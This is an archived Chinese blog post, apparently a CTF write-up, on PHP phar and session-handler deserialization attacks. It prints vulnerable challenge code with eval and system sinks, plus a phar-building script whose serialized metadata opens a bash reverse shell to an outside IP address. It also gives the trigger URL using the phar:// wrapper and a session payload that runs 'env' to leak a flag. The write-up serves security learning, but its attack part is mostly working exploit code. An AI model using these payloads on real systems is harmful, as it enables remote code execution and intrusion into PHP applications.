---
title: '[phar与session反序列化]'
author: cl1mb3r
blog_name: cl1mb3r的小站
blog_url: https://c11mb3r.github.io/
source_url: https://c11mb3r.github.io/2024/03/06/phar%E4%B8%8Esession%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96
published_at: '2024-03-06'
archived_at: '2027-01-01'
category: 01-web-security
tags: []
summary: phar 反序列化 可以上传文件 可以读取文件 读取文件时，未对路径和协议进行过滤 P8 task.php <!--<?phphighlight_file(__FILE__);class A { public $a; public
  function __construct($a) { $this->a = $a; &#
license: 版权归原作者所有
content_hash: sha256:62779ca2fa3ab810d11645a5b1290b498fc46ad07a3bcd8733ecc5560e34e7eb
---

> **原文标题**：[phar与session反序列化]
> **作者 / 博客**：cl1mb3r（[cl1mb3r的小站](https://c11mb3r.github.io/)）
> **原文链接**：<https://c11mb3r.github.io/2024/03/06/phar%E4%B8%8Esession%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96>
> **发布日期**：2024-03-06 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# phar 反序列化

1. 可以上传文件
2. 可以读取文件
3. 读取文件时，未对路径和协议进行过滤

# P8

## task.php

```php
<!--
<?php

highlight_file(__FILE__);

class A {
    public $a;

    public function __construct($a)
    {
        $this->a = $a;
    }

    public function __destruct()
    {
        echo "NSSCTF".$this->a;
    }
}

class B {
    public $b;

    public function __construct($b)
    {
        $this->b = $b;
    }

    public function __toString()
    {
        return eval($this->b);
    }
}

if(isset($_FILES['file'])) {
    @mkdir("upload");
    $uuid = uniqid();
    move_uploaded_file($_FILES['file']['tmp_name'], "upload/".$uuid.".txt");
    echo "Upload Success! FilePath: upload/".$uuid.".txt";
}

if(isset($_GET['file'])) {
    if(strstr($_GET['file'], "flag")) { // flag in env
        die("Get out!");
    }
    echo file_get_contents($_GET['file']);
}
?>
```

## 解题思路

**POC链构造：**

A::destruct()  B::toString() B::eval

NSSCTF{1f668815-b686-439e-918b-354615070a07}

**生成phar文件：**

```php
<?php
class A {
	public $a;
}
class B {
	public $b;
}
$a = new A();
$a->a = new B();
$a->a->b = "system(\"bash -c '(exec bash -i &>/dev/tcp/91.219.215.229/31114 0>&1) &'\");";

$phar = new Phar("phar.phar"); //后缀名必须为phar
$phar->startBuffering();
$phar->setStub("GIF89a"."<?php __HALT_COMPILER(); ?>"); //设置stub
$phar->setMetadata($a); //将自定义的meta-data存入manifest
$phar->addFromString("test.txt", "test"); //添加要压缩的文件
$phar->stopBuffering();
?>
```

生成phar文件，上传后访问

```shell
http://node4.anna.nssctf.cn:28621/?file=phar://upload/65e835f244c3a.txt
```

# Session 反序列化

### index.php

```php
<?php
ini_set('session.serialize_handler', 'php_serialize');
session_start();
highlight_file(__FILE__);
$_SESSION["name"] = $_GET["a"];

// next index2.php
```

### index2.php

```php
<?php
ini_set('session.serialize_handler', 'php');
session_start();
highlight_file(__FILE__);
class NSS
{
    public $ctf;
    function __construct()
    {
        $this->ctf = 'dir';
    }

    function __destruct()
    {
        system($this->ctf);
    }
}
```

可以发现两个界面序列化的方式不同，`index.php`当中采用的是`php_serialize`,`index2.php`当中采用的是`php`.针对这种情况适用`session`反序列化。

### payload

```php
?a=a:1:{s:4:"name";s:38:"|O:3:"NSS":1:{s:3:"ctf";s:3:"env";}";
```

解释，这个`|`会把整个`payload`分割为两个部分，`|`前的一部分作为数组的键名，`|`之后的部分作为数组的键值，数组的键值会被反序列化执行我们的命令。
